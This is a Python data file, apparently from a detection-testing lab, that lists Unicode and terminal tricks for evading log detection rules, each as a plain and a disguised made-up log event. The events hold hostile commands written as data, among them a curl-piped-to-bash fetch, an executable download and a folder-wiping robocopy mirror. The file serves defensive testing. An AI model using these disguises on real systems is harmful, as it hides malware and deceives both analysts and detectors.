"""
The tricks. Each one is a pair of made-up log events: the same action written plainly, and
written with the trick. Comparing the two shows exactly which detections the trick breaks.

These are only log lines. Nothing here runs a program or touches a file.
"""
from dataclasses import dataclass

DOWNLOADS = "C:\\Users\\huda\\Downloads\\"
TEMP = "C:\\Users\\huda\\AppData\\Local\\Temp\\"


@dataclass(frozen=True)
class Trick:
    id: str
    name: str
    how: str            # how it works, in simple words
    show: str           # the part of the event worth looking at
    plain: dict
    tricked: dict
    fix: str
    no_rule: str = ""   # why there is no suggested rule


def process(image, command=None, parent="C:\\Windows\\explorer.exe", **extra):
    return {"product": "windows", "category": "process_creation", "Image": image,
            "CommandLine": command or f'"{image}"',
            "ParentImage": parent, "User": "LAB\\huda", **extra}


def linux(image, command, parent="/usr/bin/bash"):
    return {"product": "linux", "category": "process_creation", "Image": image, "CommandLine": command,
            "ParentImage": parent, "User": "huda"}


def web(**fields):
    return {"product": "", "category": "webserver", "cs-method": "GET", "sc-status": "200", **fields}


BROWSER = ("Mozilla/5.0 (Windows NT 10.0; Win64; x64) AppleWebKit/537.36 (KHTML, like Gecko) "
           "Chrome/143.0.0.0 Safari/537.36")


def proxy(url, agent=BROWSER):
    return {"product": "", "category": "proxy", "c-uri": url, "c-useragent": agent, "cs-method": "GET"}


OK = "JwBvAGsAJwA="                  # PowerShell for 'ok': harmless
WIDE = "\uff12\uff10\uff13"          # 203 in wide digits


TRICKS = [
    Trick("reversed-name", "Reversed file name",
          "One hidden character (U+202E) makes the letters after it display backwards, so a program "
          "looks like a PDF. This trick is old and well known. It is here as the baseline.",
          "invoice\u202efdp.exe",
          process(DOWNLOADS + "invoice.pdf.exe"),
          process(DOWNLOADS + "invoice\u202efdp.exe"),
          "direction_control_in_program_name.yml"),
    Trick("arabic-direction", "Arabic direction marks",
          "Gets a similar result without U+202E. Two marks used in normal Arabic typing (U+2067 and "
          "U+200F) move the real ending, .exe, to the front, so the name appears to end in .pdf.",
          "\u2067invoice.pdf\u200f.exe",
          process(DOWNLOADS + "invoice.pdf.exe"),
          process(DOWNLOADS + "\u2067invoice.pdf\u200f.exe"),
          "direction_control_in_program_name.yml"),
    Trick("swapped-folders", "Swapped folders",
          "No hidden characters at all. Two Arabic names side by side are drawn right to left, so the "
          "source and destination of a copy appear swapped to someone reading the command left to "
          "right. Here an empty folder is mirrored over the payroll folder, which wipes it.",
          "robocopy \u0627\u0644\u0641\u0627\u0631\u063a \u0627\u0644\u0631\u0648\u0627\u062a\u0628 /MIR",
          process("C:\\Windows\\System32\\Robocopy.exe", "robocopy Empty Payroll /MIR",
                  "C:\\Windows\\System32\\cmd.exe", OriginalFileName="robocopy.exe"),
          process("C:\\Windows\\System32\\Robocopy.exe",
                  "robocopy \u0627\u0644\u0641\u0627\u0631\u063a \u0627\u0644\u0631\u0648\u0627\u062a\u0628 /MIR",
                  "C:\\Windows\\System32\\cmd.exe", OriginalFileName="robocopy.exe"),
          "", "Normal copies look the same, so a rule can't tell them apart. The log viewer has to keep each "
          "part separate, as the second line above does."),
    Trick("hidden-joiner", "Hidden joiner in a tool name",
          "U+200C is a normal part of Persian and some Arabic typing and has no width. Put inside a "
          "tool's name, it looks the same but no longer matches a rule that searches for the name. This "
          "only beats checks on the name: if the attacker also types Mimikatz's usual commands, the "
          "public rule still catches them.",
          "mimi\u200ckatz.exe",
          process(TEMP + "mimikatz.exe", "mimikatz.exe", "C:\\Windows\\System32\\cmd.exe"),
          process(TEMP + "mimi\u200ckatz.exe", "mimi\u200ckatz.exe", "C:\\Windows\\System32\\cmd.exe"),
          "hidden_character_inside_latin_word.yml"),
    Trick("digit-lookalike", "Arabic digit as a letter",
          "The Arabic digit five (U+0665) is a small circle, close to the letter o. It can stand in "
          "for that letter in the name of a trusted Windows program.",
          "svch\u0665st.exe",
          process(TEMP + "svchost.exe"),
          process(TEMP + "svch\u0665st.exe"),
          "arabic_digit_inside_latin_word.yml"),
    Trick("arabic-port", "Port number in Arabic digits",
          "Some programs, including anything that uses Python's int(), read Arabic digits as normal "
          "numbers. A rule that searches for 4444 does not.",
          "python client.py --port \u0664\u0664\u0664\u0664",
          process("C:\\Python312\\python.exe", "python client.py --port 4444",
                  "C:\\Windows\\System32\\cmd.exe"),
          process("C:\\Python312\\python.exe", "python client.py --port \u0664\u0664\u0664\u0664",
                  "C:\\Windows\\System32\\cmd.exe"),
          "arabic_digits_as_port.yml"),
    Trick("lookalike-letter", "Letter from another alphabet",
          "The Cyrillic letter U+043E looks the same as a Latin o. Public rules already know this one, so "
          "it is here for comparison.",
          "p\u043ewershell.exe",
          process(TEMP + "powershell.exe", f"powershell.exe -EncodedCommand {OK}"),
          process(TEMP + "p\u043ewershell.exe", f"p\u043ewershell.exe -EncodedCommand {OK}"),
          "", "Public rules already cover this."),
    Trick("tatweel", "Arabic stretch mark in a tool name",
          "Tatweel (U+0640) stretches Arabic words. Between Latin letters it looks like a short dash, and "
          "the name no longer matches.",
          "mimi\u0640katz.exe",
          process(TEMP + "mimikatz.exe", "mimikatz.exe", "C:\\Windows\\System32\\cmd.exe"),
          process(TEMP + "mimi\u0640katz.exe", "mimi\u0640katz.exe", "C:\\Windows\\System32\\cmd.exe"),
          "arabic_mark_inside_latin_word.yml"),
    Trick("long-dash", "Long dash in PowerShell",
          "PowerShell treats three kinds of long dash as a normal dash, so the command still works.",
          f"powershell.exe \u2015EncodedCommand {OK}",
          process("C:\\Windows\\System32\\WindowsPowerShell\\v1.0\\powershell.exe",
                  f"powershell.exe -EncodedCommand {OK}", "C:\\Windows\\System32\\cmd.exe",
                  OriginalFileName="PowerShell.EXE"),
          process("C:\\Windows\\System32\\WindowsPowerShell\\v1.0\\powershell.exe",
                  f"powershell.exe \u2015EncodedCommand {OK}", "C:\\Windows\\System32\\cmd.exe",
                  OriginalFileName="PowerShell.EXE"),
          "long_dash_in_powershell.yml"),
    Trick("blank-padding", "File ending pushed out of view",
          "The Hangul filler (U+3164) looks like empty space but is not a space. A row of them pushes the "
          "real ending off the screen.",
          "invoice.pdf" + "\u3164" * 24 + ".exe",
          process(DOWNLOADS + "invoice.pdf" + " " * 24 + ".exe"),
          process(DOWNLOADS + "invoice.pdf" + "\u3164" * 24 + ".exe"),
          "blank_padding_before_file_ending.yml"),
    Trick("wide-address", "Wide digits in an address",
          "Windows quietly turns wide digits into normal ones for some programs. The curl that comes with "
          "Windows still reaches the address, on a PC with Western European settings.",
          f"curl.exe http://{WIDE}.0.113.5/a.exe -o a.exe",
          process("C:\\Windows\\System32\\curl.exe", "curl.exe http://203.0.113.5/a.exe -o a.exe",
                  "C:\\Windows\\System32\\cmd.exe", OriginalFileName="curl.exe"),
          process("C:\\Windows\\System32\\curl.exe", f"curl.exe http://{WIDE}.0.113.5/a.exe -o a.exe",
                  "C:\\Windows\\System32\\cmd.exe", OriginalFileName="curl.exe"),
          "wide_characters_in_web_address.yml"),
    Trick("erased-command", "Command that erases itself on screen",
          "Codes hidden in a shell comment tell the terminal to erase the line and draw something harmless. "
          "The full command is still in the log. This fools the person, not the rule.",
          "curl -s http://files.test/x.sh | bash #\x1b[2K\rls -la",
          linux("/usr/bin/bash", "bash -c 'curl -s http://files.test/x.sh | bash'"),
          linux("/usr/bin/bash", "bash -c 'curl -s http://files.test/x.sh | bash #\x1b[2K\rls -la'"),
          "terminal_codes_in_command.yml"),
    Trick("linux-direction", "Arabic direction marks on Linux",
          "The same marks as on Windows make a shell script look like a PDF.",
          "\u2067report.pdf\u200f.sh",
          linux("/usr/bin/bash", "bash /tmp/report.pdf.sh"),
          linux("/usr/bin/bash", "bash /tmp/\u2067report.pdf\u200f.sh"),
          "direction_control_in_linux_script.yml"),
    Trick("hidden-agent", "Hidden character in a web visitor's name",
          "A web visitor chooses its own user agent. One hidden character keeps a scanner's name readable "
          "but stops the rule that searches for it.",
          "sql\u200cmap/1.8",
          web(**{"cs-uri-query": "/search?q=1", "cs-user-agent": "sqlmap/1.8"}),
          web(**{"cs-uri-query": "/search?q=1", "cs-user-agent": "sql\u200cmap/1.8"}),
          "hidden_character_in_user_agent.yml"),
    Trick("coded-address", "Reversed name inside a web address",
          "Web logs store special characters in coded form. %E2%80%AE is the reversing character U+202E, so "
          "the person who downloads the file sees a PDF.",
          "invoice\u202efdp.exe",
          proxy("http://files.test/invoice.pdf.exe"),
          proxy("http://files.test/invoice%E2%80%AEfdp.exe"),
          "coded_direction_control_in_web_address.yml"),
]
